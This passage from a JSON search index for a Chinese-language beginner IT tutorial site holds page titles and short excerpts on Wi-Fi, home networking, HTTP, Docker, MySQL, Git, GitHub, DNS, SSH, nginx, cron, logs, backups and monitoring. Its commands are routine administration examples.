  "k": " 无线网络 Wi Fi 慢， 大多不是运营商的错。 一、2.4G 和 5G 怎么选 2.4GHz 5GHz 速度 慢 快 穿墙 强 弱 干扰 多（微波炉、蓝牙） 少 覆盖 广 近 ::: tip 实用策略 近处用 5G，远处用 2.4G。 现在的路由器多数是\"双频合一\"，自动切换，但有时会\"粘\"在慢的那边。 ::: 二、信道与干扰 2.4G 只有 13 个信道， 互不重叠的只有 1、6、11 。 邻居都用信道 6，你也用 6 就会挤。 查看周围 Wi Fi 用什么信道 ： 手机 App：WiFi Analyzer 电脑： netsh wlan show networks mode=bssid 手动把路由器改到 1 或 11 ，往往立刻变快。 三、常见\"慢\"的原因 现象 原因 隔一堵墙就掉速 5G 穿墙差，换 2.4G 或加 Mesh 晚上特别慢 邻居都在用，信道拥塞 只有手机慢 手机网卡老 / 距离远 连上了但没网 路由器没拨号成功 频繁掉线 路由器过热 / 固件 bug 四、Wi Fi 6 / 6E / 7 标准 别名 特点 802.11n Wi Fi 4 老设备 802.11ac Wi Fi 5 主流 802.11ax Wi Fi 6 多设备并发强 802.11be Wi Fi 7 最新 换路由器前先看：你的手机/电脑支持吗？ 五、安全设置 项 建议 加密方式 WPA2 / W"
 },
 {
  "t": "家庭网络搭建",
  "s": "网络进阶 · IP 规划、Mesh、安全设置",
  "u": "pages/68-home-network.html",
  "k": " 家庭网络搭建 从\"能用\"到\"好用\"， 差的是一个规划。 一、典型结构 光纤入户 ↓ 光猫（运营商给） ↓ 路由器（拨号 + 分配 IP + 发 Wi Fi） ↓ ├── 有线：电脑、电视、NAS └── 无线：手机、平板、智能家居 二、两种常见接法 ① 光猫拨号（默认） 光猫自己拨号 → 路由器当\"交换机 + AP\"用 优点 ：简单，插上就行。 缺点 ：光猫性能差，设备多了卡。 ② 路由器拨号（推荐） 光猫桥接 → 路由器拨号（PPPoE） 优点 ：性能和功能都由路由器负责。 缺点 ：要进光猫改桥接（可打运营商客服要超级密码）。 三、IP 规划（重要） 给固定设备分配固定 IP ，找起来方便： 设备 建议 IP 路由器 192.168.1.1 打印机 192.168.1.10 NAS 192.168.1.20 自己电脑 192.168.1.100 做法 ：路由器里设 DHCP 静态分配 （按 MAC 绑定）。 ::: tip 为什么重要 打印机 IP 一变，所有电脑的打印机就\"脱机\"了。 固定 IP 能省很多麻烦。 ::: 四、Wi Fi 覆盖 房子大小 方案 < 80㎡ 一室 单路由器够 80~120㎡ 路由器放中间 120㎡ / 多层 Mesh 2~3 个节点 Mesh 的关键是\"有线回程\" ——节点之间用网线连，速度才不掉。 五、安全设置清单 □ 改管理密码（别用 admi"
 },
 {
  "t": "一次网页访问的完整过程",
  "s": "排错与协议 · DNS、TCP、TLS、HTTP 全链路",
  "u": "pages/31-http.html",
  "k": " 一次网页访问的完整过程 你按下回车到页面出现，中间发生了什么？ 这是网络知识的骨架。 六个阶段 1. 解析 URL 2. DNS 解析（域名 → IP） 3. 建立 TCP 连接（三次握手） 4. TLS 握手（HTTPS 才会） 5. 发送 HTTP 请求 + 接收响应 6. 浏览器渲染 1. URL 拆解 https://www.example.com:443/path/page.html?q=1 top ↑ ↑ ↑ ↑ ↑ ↑ 协议 域名 端口 路径 参数 锚点 部分 作用 https 协议（http / https / ftp） www.example.com 域名 :443 端口（https 默认 443，http 默认 80） /path/page.html 资源路径 ?q=1 查询参数（给服务器看的） top 锚点（只给浏览器看，不发到服务器） 2. DNS：域名换成 IP 电脑只认 IP，不认名字。 DNS 就是电话簿。 浏览器缓存 → 系统缓存 → hosts 文件 → 本地 DNS 服务器 → 根服务器 → ... ::: tip hosts 文件 bash C:\\Windows\\System32\\drivers\\etc\\hosts Windows /etc/hosts Linux 可以手动指定「某个域名 → 某个 IP」，优先级最高，常用来做本地测试。 ::"
 },
 {
  "t": "网页打不开怎么查",
  "s": "排错与协议 · 七种原因，一张流程图",
  "u": "pages/30-troubleshoot-web.html",
  "k": " 网页打不开，怎么查 这是最常被问的问题。 但\"打不开\"至少有七种不同的原因。 先分清楚是哪种\"打不开\" 现象 方向 所有网站都打不开 网络本身断了 / DNS 坏了 只有某个网站打不开 那个网站的问题 / 被墙 / 被拦 能打开但一直转圈 服务器慢 / 资源加载失败 显示证书错误 HTTPS 证书有问题 / 系统时间不对 打开是空白页 前端 JS 报错 / 资源 404 打不开但别的设备能打开 你这台机器的 DNS / 代理 / 防火墙 第一步：确认是不是网络断了 bash ping 8.8.8.8 能通 → 网络层没问题 ping www.baidu.com 不通但上面通了 → DNS 有问题 ::: tip 两步判断法 ping IP 通 + ping 域名 不通 = DNS 问题 。 两个都不通 = 网络本身断了 （网线、Wi Fi、路由器）。 ::: 第二步：确认 DNS bash nslookup www.baidu.com Windows nslookup www.baidu.com 8.8.8.8 指定用 Google DNS 查一次 如果加上 8.8.8.8 就能解析，说明 你默认的 DNS 有问题 。 常见修法： 系统 怎么改 Windows 网络设置 → 适配器选项 → IPv4 → 手动 DNS Linux 编辑 /etc/resolv.conf （或用 s"
 },
 {
  "t": "HTTP 缓存",
  "s": "排错与协议 · 强缓存、协商缓存、CDN 策略",
  "u": "pages/112-http-cache.html",
  "k": " HTTP 缓存 用户第二次打开页面， 应该几乎是瞬间的。 ::: tip 前置知识 先看 [一次网页访问的完整过程](31 http.html)。 ::: 一、两种缓存 类型 判断依据 结果 强缓存 浏览器自己判断， 不问服务器 直接用本地文件 协商缓存 问服务器\"变了吗\" 没变 → 304，用本地 强缓存快，协商缓存准。 二、强缓存的两个头 Cache Control: max age=31536000 Expires: Wed, 21 Oct 2026 07:28:00 GMT 头 说明 Cache Control 相对时间（秒）， 优先 Expires 绝对时间，老写法 常见值 值 含义 no store 完全不缓存 no cache 可以存，但 每次都要验证 max age=3600 1 小时内直接用 public 可被 CDN 缓存 private 只浏览器缓存 ::: warn no cache ≠ 不缓存 no store 才是完全不存。 no cache 是\"存但要问一下\"——它其实属于协商缓存。 ::: 三、协商缓存的两个组合 ① ETag + If None Match （内容指纹） 响应：ETag: \"abc123\" 下次请求：If None Match: \"abc123\" 没变 → 304 Not Modified ② Last Modified + If"
 },
 {
  "t": "Docker",
  "s": "工具与环境 · 容器是什么，为什么轻",
  "u": "pages/23-docker.html",
  "k": " Docker 一个让你「装软件不再污染系统」的工具。 现在业界几乎都在用。 一句话 容器 = 打包好的程序，连它需要的一切。 跑起来像一个极小的独立系统，但比虚拟机轻得多——因为它 不模拟硬件，共用宿主的内核 。 和虚拟机的区别 虚拟机 容器 模拟什么 整套虚拟硬件 不模拟，直接用宿主内核 里面装什么 完整操作系统 只要程序和依赖 大小 几 GB 几 MB ~ 几百 MB 启动 几十秒 毫秒级 隔离程度 强（硬件级） 弱一些（进程级） ::: tip 一个比方 虚拟机是「每户自带厨房水电表」；容器是「一栋公寓，共用大楼管道，各自独立门户」。 ::: 镜像 vs 容器 概念 是什么 比方 镜像 image 只读模板 食谱 容器 container 按镜像跑起来的实例 做出来的菜 一个镜像能跑出十个容器，互相独立。 常用命令 bash docker ps 正在运行的容器 docker ps a 所有容器（含已停） docker images 本地镜像 docker run d p 8080:80 nginx 后台跑，映射端口 docker logs 容器名 看日志 docker exec it 容器名 bash 进容器 docker stop 容器名 停 docker rm 容器名 删 ::: warn 国内拉镜像会失败 报错长这样： dial tcp ...:443: connec"
 },
 {
  "t": "MySQL",
  "s": "工具与环境 · 数据库到底存什么",
  "u": "pages/24-mysql.html",
  "k": " MySQL：数据库到底存什么 用文件也能存数据， 为什么还要数据库？ 一、先看\"不用数据库\"会怎样 假设你用 Excel 存学生成绩： 成绩.xlsx 姓名 班级 语文 数学 张三 一班 85 92 刚开始没问题。但需求一多： 需求 文件方案的困境 两个人同时改 后保存的覆盖前面的 查\"一班数学 90 分以上\" 手动筛选，几万行要等 删了一个学生 其他表里的记录还在（数据不一致） 程序崩了 写到一半，文件损坏 要保证\"转账不能只扣不加\" 做不到 数据库就是为解决这五件事而生的。 二、数据库解决什么 问题 数据库的方案 并发修改 锁 + 事务 快速查询 索引 数据一致 约束（主键、外键、唯一） 崩溃恢复 日志（redo/undo） 多步操作要么全成 事务 ::: tip 一句话 数据库 = 一个\"保证数据正确\"的软件。 ::: 三、表、行、列、主键 数据库 database └── 表 table（student） ├── 列 column：id、name、class、score └── 行 row：一条记录 主键（primary key） ：唯一标识一行的字段，通常是自增 id。 sql CREATE TABLE student ( id INT PRIMARY KEY AUTO_INCREMENT, name VARCHAR(50) NOT NULL, class_id INT"
 },
 {
  "t": "数据库进阶",
  "s": "工具与环境 · 索引、事务、表设计、备份",
  "u": "pages/48-db-advanced.html",
  "k": " 数据库进阶 会写 SELECT 只是开始。 索引、事务、设计 才是真正拉开差距的地方。 一、索引：为什么查得快 没有索引，数据库要 一行行翻 （全表扫描）。 有索引，就像书后面的索引页—— 直接跳到那一页 。 sql CREATE INDEX idx_name ON student(name); 说法 解释 有索引 快速定位，代价是占空间、写变慢 没索引 查询慢，但插入快 ::: warn 不是越多越好 每个索引都要在插入/更新时维护。 只给常查的字段加索引。 ::: 什么时候该加 ： 经常出现在 WHERE 里的字段 经常 ORDER BY 的字段 外键字段 加在哪里不对 ： 很少查的字段 值很少的字段（比如性别，只有两三个值） 二、事务：要么全成，要么全不成 经典例子：转账 sql START TRANSACTION; UPDATE account SET money = money 100 WHERE id = 1; UPDATE account SET money = money + 100 WHERE id = 2; COMMIT; 如果中间出错， ROLLBACK 撤销全部。 ACID 四个特性 字母 含义 A 原子性 要么都做，要么都不做 C 一致性 从一种合法状态到另一种合法状态 I 隔离性 并发事务互不干扰 D 持久性 提交后永久保存 三、表设计的三个原则 ① "
 },
 {
  "t": "Git 入门",
  "s": "工具与环境 · 版本管理，写代码的第一道保险",
  "u": "pages/25-git.html",
  "k": " Git：为什么必须有版本管理 你肯定做过这种事： 论文_最终版.docx 、 论文_真的最终版.docx …… 一、没有版本管理的痛 场景 后果 改崩了想退回去 找不回上一版 两个人同时改 谁的覆盖谁的说不清 想知道\"这行是谁改的\" 查不到 想同时试两种方案 只能复制文件夹 线上出问题要回滚 手忙脚乱 Git 就是来解决这五件事的。 二、Git 的核心：快照，不是差异 很多人以为 Git 存的是\"每次改了什么\"。 其实 Git 存的是\"每次提交时，整个项目的样子\" （快照）。 提交1：A(a) B(b) 提交2：A(a) B(b2) C(c) ← 完整保存 没变的文件不重复存，只是指向同一个对象。 所以又快又省空间。 ::: tip 为什么分支这么便宜 因为\"一个分支\"只是一个指针，指向某个提交。 创建分支 ≈ 写一个 41 字节的文件。 ::: 三、三个区域 工作区（你改的文件） ↓ git add 暂存区（准备提交的内容） ↓ git commit 版本库（历史记录） ↓ git push 远程仓库 区域 命令 说明 工作区 直接改文件 还没被 Git 记录 暂存区 git add 挑选要提交的改动 版本库 git commit 生成一个快照 远程 git push 同步给别人 ::: warn 为什么要\"暂存区\"这个中间层 因为它让你 挑选 要提交哪些改动。 改了两个功能，"
 },
 {
  "t": "Git 深入",
  "s": "工具与环境 · rebase、stash、reflog、救火场景",
  "u": "pages/113-git-deep.html",
  "k": " Git 深入：rebase、stash、reflog 除了 add/commit/push， 还有几个能救命的东西。 ::: tip 前置知识 先看 [Git 入门](25 git.html)、[分支与 Pull Request](32d github workflow.html)。 ::: 一、stash：临时存一下 场景 ：改了一半，要切分支修 bug。 bash git stash 存起来 git stash list 看存了哪些 git stash pop 取出来（并从栈里删掉） git stash apply 取出来（保留栈） git stash drop 删掉最近一个 ::: tip 常用组合 bash git stash u 连未跟踪的文件一起存 git stash show p 看存了什么改动 ::: 二、reflog：后悔药 误删分支、reset 错了？reflog 能救回来。 bash git reflog 输出： a1b2c3d HEAD@{0}: reset: moving to HEAD~1 d4e5f6a HEAD@{1}: commit: 修复登录 找到那个 commit 的哈希，然后： bash git reset hard d4e5f6a ::: warn reflog 有时限 默认保留 30~90 天，过期就没了。 而且它只在本地，别指望远程有"
 },
 {
  "t": "分支模型与工作流",
  "s": "工具与环境 · 主干开发、GitHub Flow、命名规范",
  "u": "pages/114-git-model.html",
  "k": " 分支模型与工作流 团队协作， 先说清楚\"代码怎么流\"。 ::: tip 前置知识 先看 [分支与 Pull Request](32d github workflow.html)。 ::: 一、三种常见模型 模型 适合 复杂度 主干开发 小团队、持续集成 低 Git Flow 版本化发布（如客户端） 高 GitHub Flow Web 项目、快速迭代 中 二、主干开发（最简单） main ──●──●──●──●──●── ↑ 每次提交都是可发布的 做法 ：直接在小分支上改，改完立刻合并到 main。 要求 ：自动化测试要够（否则 main 容易坏）。 三、GitHub Flow（推荐） 1. 从 main 开分支 2. 改代码、提交 3. 推上去、开 PR 4. review + 自动化测试 5. 合并到 main 6. 自动部署 分支活不过几天。 四、Git Flow（重） main 发布版本（只打 tag） hotfix/ 紧急修复 release/ 发布准备 develop 开发主线 feature/ 功能 适合有明确版本号的软件 （客户端、SDK）。 Web 项目用它太重了。 五、分支命名 feature/user login 新功能 fix/login crash 修 bug hotfix/payment error 紧急修复 refactor/api layer 重构"
 },
 {
  "t": "效率工具与技巧",
  "s": "工具与环境 · 快捷键、压缩、PDF、搜索语法",
  "u": "pages/37-tools.html",
  "k": " 效率工具与技巧 这些不考，但 每天能省你半小时。 ![快捷键练熟，效率翻倍](../assets/img/tools.svg) 一、通用快捷键（Windows） 按键 作用 Win 开始菜单 Win + E 资源管理器 Win + D 显示桌面 Win + L 锁屏 Win + V 剪贴板历史 （可存多项） Win + Shift + S 截图 （矩形/窗口/全屏） Win + Tab 任务视图 Alt + Tab 切换窗口 Ctrl + Shift + Esc 任务管理器 Win + . 表情符号 Win + ↑/↓ 窗口最大化/还原 Win + ←/→ 窗口靠左/靠右 ::: tip 最值得练的三个 Win + V （剪贴板历史）、 Win + Shift + S （截图）、 Win + E （开文件夹）。 练熟这三个，日常效率立刻不一样。 ::: 二、浏览器快捷键 按键 作用 Ctrl + T 新标签 Ctrl + W 关标签 Ctrl + Shift + T 恢复刚关的标签 Ctrl + L 定位地址栏 Ctrl + F 页内搜索 Ctrl + Shift + N 无痕窗口 F12 开发者工具 Ctrl + 数字 切换到第 N 个标签 三、文件管理技巧 技巧 做法 显示扩展名 查看 → 显示 → 文件扩展名 批量重命名 全选 → F2 → 输入名字（自动编号） 快速定位 "
 },
 {
  "t": "GitHub 入门",
  "s": "GitHub · 注册、建仓库、README",
  "u": "pages/32-github.html",
  "k": " GitHub 入门：账号与第一个仓库 上一篇是速览，这一篇开始动手。 跟着做，20 分钟能有一个自己的仓库。 一、注册账号 1. 打开 github.com ，点右上角 Sign up 2. 填邮箱 → 密码 → 用户名 3. 用户名会成为你的主页地址： github.com/你的用户名 ::: tip 用户名怎么取 用英文 + 数字，别用中文和特殊符号。 以后简历上会写它 ，建议用真实姓名拼音或长期用的昵称。 ::: 4. 验证邮箱（注册后去邮箱点链接） 5. 建议顺手开 两步验证（2FA） ：Settings → Password and authentication ::: warn 2FA 一定要存恢复码 开了 2FA，手机丢了没恢复码就进不去。 把恢复码打印或存到离线文件里。 ::: 二、界面长什么样 登录后你会看到： ┌──────────────────────────────────────────────┐ │ 搜索框 通知 加号 头像 │ ├──────────────────────────────────────────────┤ │ 左侧：你的仓库列表 / 关注的动态 │ │ 中间：动态流（谁 star 了什么、谁提交了代码） │ └──────────────────────────────────────────────┘ 区域 用途 搜索框 找仓库"
 },
 {
  "t": "在 GitHub 上找东西",
  "s": "GitHub · 搜索语法、判断项目质量",
  "u": "pages/32b-github-find.html",
  "k": " 在 GitHub 上找东西 很多人只会点\"搜索\"然后一脸茫然。 搜索语法是门手艺。 一、先分清四个搜索范围 GitHub 的搜索框默认搜 仓库 ，但你可以切换： 仓库 Repositories ← 找项目 代码 Code ← 找具体某段代码（需要登录） 用户 Users ← 找人 问题 Issues ← 找报错、找需求 在结果页左侧点一下就能切。 二、五个必会的搜索语法 1. 按星标数排序 vue stars: 1000 找「Vue 相关、星标超过 1000」的仓库—— 星标多通常意味着质量高、维护好 。 2. 按语言 language:python 爬虫 language:javascript 音乐播放器 3. 按更新时间 topic:web pushed: 2026 01 01 pushed 是\"最后提交时间\"。 两三年没更新的项目要谨慎用。 4. 组合条件 language:python stars: 500 forks: 100 pushed: 2026 01 01 这一条能筛掉 95% 的垃圾项目。 5. 在代码里搜（最有用） 在搜索结果页切到 Code ： \"XXXError\" language:python repo:owner/name 某个函数名 ::: tip 这招能救命 报错搜不到？ 直接搜报错原文 ，把语言限定加上。 很多坑别人早就踩过了，关键是搜对地方。"
 },
 {
  "t": "下载与安装",
  "s": "GitHub · Releases、ZIP、clone、镜像",
  "u": "pages/32c-github-download.html",
  "k": " 下载：Clone、ZIP、Releases 「下载」在 GitHub 上有四种意思， 选错了会白忙一场。 一、先看你要什么 你想要 该点哪 能直接用的软件/安装包 Releases 看代码、自己改 Code → Download ZIP，或 git clone 只是想读一读 直接在线看，不用下 参与开发 git clone（后面还要 push） ::: danger 最常见的误会 新手点 Code → Download ZIP ，下下来发现\"怎么用不了\"—— 因为那是源代码，不是编译好的程序。 要装软件，去找 Releases 。 ::: 二、Release：给普通用户准备的 在仓库页面右侧栏找 Releases （有的项目在 About 下面）。 点进最新版本，看 Assets 列表： LumeSetup 1.1.6.exe 88.6 MB ← Windows 安装包 source code (zip) ← 源码，别点 source code (tar.gz) ← 源码，别点 文件名特征 平台 .exe / .msi Windows .dmg / .pkg macOS .AppImage / .deb Linux .apk Android Source code 源码 ::: tip 认准 \"Latest\" 标记 绿色小标签 Latest 表示最新稳定版。 ::: 下载完验一下"
 },
 {
  "t": "分支与 Pull Request",
  "s": "GitHub · 提交流程、冲突、协作",
  "u": "pages/32d-github-workflow.html",
  "k": " 分支与 Pull Request 一个人写代码也要用分支；多人协作更离不开 PR。 一、为什么要分支 main（主分支）—— 永远是能跑的版本 ├── feature login 做登录功能 ├── fix typo 修个错别字 └── test api 试试新接口 每个功能一条分支，坏了不影响主干。 ::: tip 一句话理解 分支 = 给你的改动开一个平行世界 。 改好了合并回来，改砸了直接删掉。 ::: 二、分支的基本操作 bash git branch 看所有分支 git branch feature login 新建分支 git checkout feature login 切换过去 git checkout b feature x 新建并切换（一步到位） git merge feature login 在当前分支上合并 feature login git branch d feature login 删除已合并的分支 三、一次完整的开发流程 bash 1. 从最新的 main 开分支 git checkout main git pull git checkout b feature search 2. 写代码，随时提交 git add . git commit m \"feat: 增加搜索框\" 3. 推送分支到远程 git push u origin feature s"
 },
 {
  "t": "Actions、Pages 与协议",
  "s": "GitHub · 自动化、免费建站、开源协议",
  "u": "pages/32e-github-extra.html",
  "k": " 周边：Actions、Pages、协议、Markdown GitHub 不只是代码仓库，它还有一整套\"配套服务\"。 一、Issues：问题与需求 Issue = 一条待办 / 一个 bug / 一个需求。 标题：搜索框在 Safari 下不显示 正文：步骤、期望结果、实际结果、截图、环境 标签：bug / enhancement / question ::: tip 提 Issue 的正确姿势 带上： 环境（系统/浏览器版本）、复现步骤、期望结果、实际结果 。 只说「不能用了」，别人没法帮你。 ::: 二、Actions：自动化流水线 提交代码后自动跑一系列任务。 比如： 自动测试 自动打包 自动部署到服务器 自动发布 Release 配置文件放在 .github/workflows/ 下，YAML 格式： yaml name: build on: [push] jobs: build: runs on: ubuntu latest steps: uses: actions/checkout@v4 uses: actions/setup node@v4 with: node version: 20 run: npm install run: npm run build 意思是 ：每次 push → 起一台 Ubuntu → 装 Node → 装依赖 → 构建。 ::: tip 免"
 },
 {
  "t": "域名、DNS 与建站",
  "s": "建站与运维 · 从本地能跑到别人能访问",
  "u": "pages/45-domain.html",
  "k": " 域名、DNS 与建站 从\"我电脑上能跑\"到\"别人能访问\"，中间隔着这几件事。 一、一个网址是怎么工作的 你输入 www.example.com ↓ DNS 解析成 123.45.67.89 ↓ 浏览器连 123.45.67.89 的 443 端口 ↓ 服务器返回网页 二、域名的结构 www.example.com. ↑ ↑ ↑ ↑ 子域 主域 顶级域 根 部分 说明 例子 顶级域 (TLD) .com .cn .org .net 通用 主域 你买的那部分 example 子域 自己随便加 www blog api ::: tip 子域不用另买 买了 example.com ， blog.example.com 、 api.example.com 都能免费用。 ::: 三、DNS 记录类型 类型 作用 例子 A 域名 → IPv4 @ → 123.45.67.89 AAAA 域名 → IPv6 CNAME 域名 → 另一个域名 www → example.com MX 邮件服务器 TXT 验证/说明文本 域名验证、SPF NS 指定由哪台 DNS 服务器管 新手只需要会 A 和 CNAME。 四、建站的四种方式 方式 成本 适合 GitHub Pages 免费 静态网页、作品集 静态托管 （Vercel / Netlify） 免费额度 前端项目 云服务器 （ECS/轻量） 几十~几"
 },
 {
  "t": "SSH 远程连接",
  "s": "建站与运维 · 免密登录、传文件、排错",
  "u": "pages/46-ssh.html",
  "k": " SSH 远程连接 管理服务器、连 Git 仓库、传文件—— 都靠它。 一、SSH 是什么 加密的远程登录协议。 你的电脑 ──加密隧道──► 服务器 连上去之后，你敲的命令实际在服务器上执行。 二、最基础的连接 bash ssh 用户名@服务器IP 例：ssh root@123.45.67.89 第一次连接会问： The authenticity of host ... can't be established. Are you sure you want to continue connecting (yes/no)? 输 yes ，它会把服务器指纹存到 ~/.ssh/known_hosts 。 三、免密登录（密钥认证） 比密码安全，也更方便。 bash 1. 生成密钥对（一路回车） ssh keygen t ed25519 C \"你的邮箱\" 生成两个文件： ~/.ssh/id_ed25519 私钥（绝不外传） ~/.ssh/id_ed25519.pub 公钥（可以随便给） 2. 把公钥传到服务器 ssh copy id 用户名@服务器IP 3. 之后直接 ssh 就行，不用密码 ::: danger 私钥绝对不能泄露 id_ed25519 （没有 .pub）是私钥。 给了别人 = 把你所有服务器的钥匙给了别人。 ::: 四、常用参数 bash ssh p 2222 用户@IP"
 },
 {
  "t": "Linux 软件包管理",
  "s": "建站与运维 · apt、换源、第三方源",
  "u": "pages/47-apt.html",
  "k": " Linux 软件包管理 在 Linux 里装软件，不是\"下载 exe 双击\"，而是 从软件源里装 。 一、apt 是什么 Ubuntu/Debian 的包管理器。 软件源（服务器上的软件仓库） ↓ apt 下载并安装 你的电脑 命令 作用 apt update 更新软件清单 （不是升级软件！） apt upgrade 升级已装的软件 apt install 包名 安装 apt remove 包名 卸载 apt purge 包名 卸载 + 删配置 apt search 关键词 搜索 apt show 包名 看详情 ::: warn update 和 upgrade 的区别 update ：去服务器 核对 有哪些新版本（改的是清单） upgrade ： 真的升级 已装的软件 装东西前先 update，不然可能装到旧版本。 ::: 二、完整的安装流程 bash sudo apt update 1. 更新清单 sudo apt install nginx 2. 安装 systemctl status nginx 3. 确认服务起来了 三、软件源在哪 /etc/apt/sources.list /etc/apt/sources.list.d/ .sources Ubuntu 24.04+ 用新格式（ .sources ）： Types: deb URIs: http://archive.u"
 },
 {
  "t": "部署实战",
  "s": "建站与运维 · nginx、HTTPS、后台常驻",
  "u": "pages/79-deploy.html",
  "k": " 部署实战 \"我电脑上能跑\"和\"别人能访问\"， 中间隔着一整套流程。 一、先搞清楚你要部署什么 类型 产物 部署到哪 纯静态（HTML/CSS/JS） 一个文件夹 静态托管 / nginx 前端 SPA（Vue/React） dist/ 静态托管 / nginx 后端接口 一个常驻进程 服务器 + systemd 前后端都要 两者都部署 同上 + 反代 先分清类型，再选方案。 二、先本地构建成功 bash npm run build 产物在 dist/ 。 ::: danger 构建不过就别谈部署 先解决构建报错。 npm run dev 能跑 ≠ npm run build 能过。 ::: 三、方案一：静态托管（最省事） Vercel / Netlify / GitHub Pages 1. 代码推到 GitHub 2. 平台连仓库 3. 自动识别框架、自动构建 4. 得到网址 每次 push 自动更新 ——这就是\"持续部署\"。 适合 ：纯前端、个人项目、演示。 四、方案二：nginx（最常见） ① 传文件 bash scp r dist/ root@服务器IP:/var/www/html/ ② 装 nginx bash sudo apt update sudo apt install nginx ③ 配置 /etc/nginx/sites available/default ： "
 },
 {
  "t": "定时任务",
  "s": "建站与运维 · cron 表达式、systemd timer",
  "u": "pages/88-cron.html",
  "k": " 定时任务：让机器按时干活 备份、清理、抓数据、发提醒—— 都该自动跑。 一、为什么需要它 每天手动备份数据库 → 忘了就没了 每小时清理临时文件 → 懒得清，磁盘满了 每天早上抓一次数据 → 起不来就没抓 只要\"按固定时间重复\"的事，都该交给定时任务。 二、cron 的工作原理 系统里有个叫 crond 的守护进程， 每分钟醒来一次 ，检查： 有没有任务该执行了？ 有就执行。 所以 cron 的最小精度是 1 分钟。 ::: tip 为什么不是精确到秒 cron 是几十年前设计的，秒级需求很少。 要秒级用 systemd timer 或写个循环脚本。 ::: 三、五个字段 命令 │ │ │ │ │ │ │ │ │ └── 星期几（0 7，0 和 7 都是周日） │ │ │ └───── 月（1 12） │ │ └──────── 日（1 31） │ └─────────── 时（0 23） └────────────── 分（0 59） 写法 含义 0 3 每天 3:00 /10 每 10 分钟 0 9 1 每周一 9:00 0 0 1 每月 1 号 0:00 30 8 18 1 5 工作日 8:30~18:30 每小时半点 不用背，[crontab.guru](https://crontab.guru) 填一填就出来。 四、怎么用 bash crontab e 编辑（第一次会让"
 },
 {
  "t": "nginx 配置详解",
  "s": "建站与运维 · location、反代、HTTPS、502",
  "u": "pages/147-nginx.html",
  "k": " nginx 配置详解 服务器上最常见的那一层， 大多数问题都在这。 ::: tip 前置知识 先看 [部署实战](79 deploy.html)、[域名、DNS 与建站](45 domain.html)。 ::: 一、nginx 干什么 用途 说明 静态网站 托管 HTML/CSS/JS 反向代理 把请求转给后端 负载均衡 多台后端分流 HTTPS 终止 证书配在这 二、配置文件在哪 /etc/nginx/nginx.conf 主配置 /etc/nginx/sites available/ 可用站点 /etc/nginx/sites enabled/ 启用的（软链到 available） /etc/nginx/conf.d/ 额外配置 改完一定先测： bash sudo nginx t sudo systemctl reload nginx ::: warn 别用 restart reload 是平滑重载，不断连接。 restart 会短暂断服。 改配置用 reload。 ::: 三、最小站点配置 nginx server { listen 80; server_name example.com www.example.com; root /var/www/html; index index.html; location / { try_files $uri $uri/ /ind"
 },
 {
  "t": "日志分析",
  "s": "建站与运维 · 访问日志、业务日志、命令统计",
  "u": "pages/148-log.html",
  "k": " 日志分析 出问题时， 日志是唯一的证人。 ::: tip 前置知识 先看 [nginx 配置详解](147 nginx.html)、[系统监控](87 monitor.html)。 ::: 一、日志分三类 类型 内容 访问日志 谁、什么时候、访问了什么、结果 错误日志 报错、异常 业务日志 你的代码打的（关键步骤） 二、nginx 访问日志 1.2.3.4 [05/Dec/2026:10:23:45 +0800] \"GET /index.html HTTP/1.1\" 200 1234 \" \" \"Mozilla/5.0\" 字段 含义 1.2.3.4 客户端 IP 时间 请求时间 \"GET /index.html\" 请求行 200 状态码 1234 响应字节数 \"Mozilla/5.0\" User Agent 常用统计 bash 访问量最多的 IP（前 10） awk '{print $1}' access.log sort uniq c sort rn head 10 状态码分布 awk '{print $9}' access.log sort uniq c sort rn 404 最多的路径 awk '$9 == 404 {print $7}' access.log sort uniq c sort rn head 实时看 tail f access.log 三、业务日志怎么写 "
 },
 {
  "t": "备份与恢复演练",
  "s": "建站与运维 · 3-2-1、数据库 dump、演练",
  "u": "pages/149-backup.html",
  "k": " 备份与恢复演练 没恢复过的备份，不算备份。 ::: tip 前置知识 先看 [信息安全常识](36 security.html)、[磁盘与文件系统](86 disk.html)。 ::: 一、3 2 1 原则 3 份数据 2 种介质 1 份异地/离线 例子 说明 本机硬盘 第 1 份 移动硬盘 第 2 份（不同介质） 云盘 第 3 份（异地） 二、备份什么 类型 内容 数据 文档、照片、代码 配置 环境变量、nginx 配置 数据库 定期 dump 系统 装好环境的镜像 ::: warn 别只备份\"文件\" 数据库要单独 dump， 直接拷数据文件可能不一致 。 配置文件也常被忘掉。 ::: 三、数据库备份 bash 单库 mysqldump u root p 库名 backup_$(date +%F).sql 所有库 mysqldump u root p all databases all.sql 压缩 mysqldump u root p 库名 gzip backup.sql.gz 恢复： bash mysql u root p 库名 < backup.sql gunzip < backup.sql.gz mysql u root p 库名 四、文件备份 bash rsync 增量同步 rsync avz delete /data/ /backup/data/ 打包 tar c"
 },
 {
  "t": "服务监控与告警",
  "s": "建站与运维 · 健康检查、四个黄金指标",
  "u": "pages/150-monitor.html",
  "k": " 服务监控与告警 出事了你得 比别人先知道。 ::: tip 前置知识 先看 [系统监控](87 monitor.html)。 ::: 一、监控什么 层次 指标 机器 CPU、内存、磁盘、网络 服务 进程活着吗、端口通吗 接口 响应时间、错误率、QPS 业务 订单数、注册数、支付成功率 依赖 数据库、Redis、第三方接口 二、四个黄金指标 延迟 Latency 请求多快 流量 Traffic 多少请求 错误 Errors 多少失败 饱和度 Saturation 资源用了多少 任何系统都可以从这四个维度看。 三、最简单的监控：脚本 + 定时 bash !/bin/bash check.sh if ! curl sf http://localhost:3000/health /dev/null; then echo \"服务挂了\" mail s \"告警\" you@example.com systemctl restart myapp fi bash /5 /home/user/check.sh 小项目这样够了。 四、健康检查接口 js app.get('/health', async (req, res) = { try { await db.query('SELECT 1') res.json({ status: 'ok', time: Date.now() }) } catch ("
 },
 {
  "t": "Linux 常用服务搭建",
  "s": "建站与运维 · Samba、远程桌面、内网穿透",
  "u": "pages/190-services.html",
  "k": " Linux 常用服务搭建 一台服务器能当十台用， 看你装什么。 一、服务是什么 一个一直在后台跑、等着别人来访问的程序。 装好 → 启动 → 设开机自启 → 配防火墙 → 访问 这五步是所有服务的通用流程。 二、通用流程（背下来） bash sudo apt update && sudo apt install 服务名 sudo systemctl enable now 服务名 sudo systemctl status 服务名 sudo ufw allow 端口 命令 作用 enable now 开机自启 + 立即启动 status 看状态和最近日志 journalctl u 服务名 f 实时看日志 三、Web 服务：nginx bash sudo apt install nginx sudo systemctl enable now nginx curl http://localhost 配置在 /etc/nginx/ ，改完 nginx t 再 reload 。 详见 [nginx 配置详解](147 nginx.html)。 四、数据库：MySQL bash sudo apt install mysql server sudo mysql_secure_installation sudo systemctl enable now mysql ::: warning 只监听"
 },
 {
